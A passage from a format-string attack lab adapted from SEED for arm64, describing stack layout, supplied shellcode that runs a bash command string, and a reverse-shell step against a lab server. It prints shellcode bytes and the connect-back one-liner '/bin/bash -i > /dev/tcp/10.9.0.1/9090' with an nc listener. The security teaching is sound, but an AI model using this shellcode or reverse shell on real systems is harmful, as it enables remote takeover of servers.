Now we are ready to go after the crown jewel of this attack, code injection. We would like to inject a piece of malicious code, in its binary format, into the server's memory, and then use the format-string vulnerability to modify the return address field of a function, so that when the function returns, it jumps to our injected code. We continue to use `10.9.0.5`.

The technique used for this task is similar to that in the previous task: they both modify a number in memory. The previous task modifies the `target` variable, while this task modifies the return-address field of a function. You need to figure out the address of the return-address field from the information printed by the server.

### Understanding the stack layout

To succeed in this task, it is essential to understand the stack layout when the `printf()` function is invoked inside `myprintf()`. SEED's figure shows it, from higher addresses to lower ones:

- `main()`'s frame, with `buf[1500]` at its bottom. The input provided by remote users is stored here. Marker ③ is the start of `buf`.
- `myprintf()`'s frame, with the argument `msg` (a pointer to `buf`) at its top and the saved return address below it. Marker ② is the return address of `myprintf()`.
- `printf()`'s frame, with the format string argument (a pointer to `msg`) at its top. Marker ① is the format string argument. The pointer that `%x` walks along the arguments starts just above ①.

It should be noted that we intentionally placed a dummy stack frame between `main` and `myprintf`, but it is not shown.

> **Questions:** Before working on this task, you need to answer the following questions (include your answers in the lab report):
>
> - **Question 1:** What are the memory addresses at the locations marked by ② and ③?
> - **Question 2:** How many `%x` format specifiers do we need to move the format string argument pointer to ③? Remember, the argument pointer starts from the location above ①.

> **Note:** the answers are for arm64, where a function's return address is kept in the register `x30`. `myprintf()` saves it in its frame, at `[x29+8]`, next to the saved frame pointer `x29`. The server prints `x29` as `Frame Pointer (inside myprintf)`. The Concepts step explains where `printf()` finds its arguments on arm64.

> **Differs from SEED:** SEED shows the stack layout as a figure; here it is described in words. SEED's picture is for x86, where the format string's address is on the stack. On arm64 it is passed in register `x0`, so there is no ① on the stack and `%x` starts at `printf()`'s saved copy of `x1`. Markers ② and ③ mean the same as in SEED. The questions' answers are for arm64.

### Shellcode

Shellcode is the code an attacker injects to launch a shell. It is basically a piece of code that launches a shell, and is usually written in assembly. We only provide the binary version of a generic shellcode, without explaining how it works, because it is non-trivial. If you are interested in how exactly shellcode works, you can learn that from a separate SEED lab called Shellcode Lab.

The arm64 shellcode is in `~/lab/attack-code/exploit.py`:

```python
shellcode= (
   "\x0b\x05\x01\x10\x0c\x04\x84\xd2\x73\x01\x0c\xcb\x29\x01\x09\x4a"
   ... (lines omitted) ...
   "\x94\x02\x14\xca\xe2\x03\x14\xaa\xa8\x1b\x80\xd2\xe1\x66\x02\xd4"
   "/bin/bash*"
   "-c****"
   "/bin/ls -l; echo Hello 64; /bin/tail -n 4 /etc/passwd          *"
   "AAAAAAAA"   # Placeholder for argv[0] --> "/bin/bash"
   "BBBBBBBB"   # Placeholder for argv[1] --> "-c"
   "CCCCCCCC"   # Placeholder for argv[2] --> the command string
   "DDDDDDDD"   # Placeholder for argv[3] --> NULL
).encode('latin-1')
```

The shellcode runs the `/bin/bash` shell program, but it is given two arguments, `-c` and a command string. This indicates that the shell program will run the commands in the second argument. The `*` at the end of these strings is only a placeholder, and it is replaced by one byte of `0x00` during the execution of the shellcode. Each string needs a zero at the end, but we cannot put zeros in the shellcode. Instead, we put a placeholder at the end of each string, and then dynamically put a zero in the placeholder during the execution.

If we want the shellcode to run some other commands, we just need to modify the command string. However, when making changes, we need to make sure not to change the length of this string, because the starting position of the placeholder for the `argv[]` array, which is right after the command string, is hard-coded in the binary part of the shellcode. If we change the length, we need to modify the binary part. To keep the `*` at the end of this string at the same position, you can add or delete spaces.

### Your task

Construct your input, feed it to the server program, and demonstrate that you can successfully get the server to run your shellcode. In your lab report, explain how your format string is constructed. Mark on the stack layout where your malicious code is stored (give the concrete address).

If your attack works, the server runs the command in your shellcode, and its output appears in the server's log. SEED's default command prints `Hello 64`.

**Getting a reverse shell.** We are not interested in running some pre-determined commands. We want to get a root shell on the target server, so we can type any command we want. Since we are on a remote machine, if we simply get the server to run `/bin/bash`, we won't be able to control the shell program. A reverse shell is a typical technique to solve this problem. The section below gives detailed instructions on how to run a reverse shell. Modify the command string in your shellcode, so you can get a reverse shell on the target server. Include screenshots and an explanation in your lab report.

### Guidelines on reverse shell

The key idea of a reverse shell is to redirect its standard input, output and error devices to a network connection, so the shell gets its input from the connection and prints its output to the connection. At the other end of the connection is a program run by the attacker; the program simply displays whatever comes from the shell, and sends whatever the attacker types to the shell, over the network connection.

A commonly used program by attackers is `netcat`, which, if running with the `-l` option, becomes a TCP server that listens for a connection on the specified port. Start it in your second terminal:

```
$ nc -nv -l 9090
Listening on 0.0.0.0 9090
```

then make the server run the following command, which emulates what attackers run after compromising a server:

```
/bin/bash -i > /dev/tcp/10.9.0.1/9090 0<&1 2>&1
```

- `/bin/bash -i`: an interactive shell, with a prompt
- `> /dev/tcp/10.9.0.1/9090`: the shell's output (file descriptor 1) goes to a TCP connection to port 9090 of `10.9.0.1`, your machine
- `0<&1`: its input (file descriptor 0) comes from the same connection
- `2>&1`: so do its errors (file descriptor 2)

When the shell starts, `nc` prints `Connection received on 10.9.0.5 ...`, and what you type runs on the server.

> **Note:** your `nc` can listen on port 9090 even though the servers use it too, because each server is on its own host.

> **Differs from SEED:** SEED shows addresses `10.0.2.5` and `10.0.2.6` for this explanation; here the attacker is `10.9.0.1`.

> **Check:** the Check passes when `server-1` has run a program from your payload, or while a program your payload started, such as a reverse shell, is running on `server-1`. It does not read the log text: it looks at which program the server's child ran, and whether a program your payload started is still running. If you use a reverse shell, keep it open while you press Check.
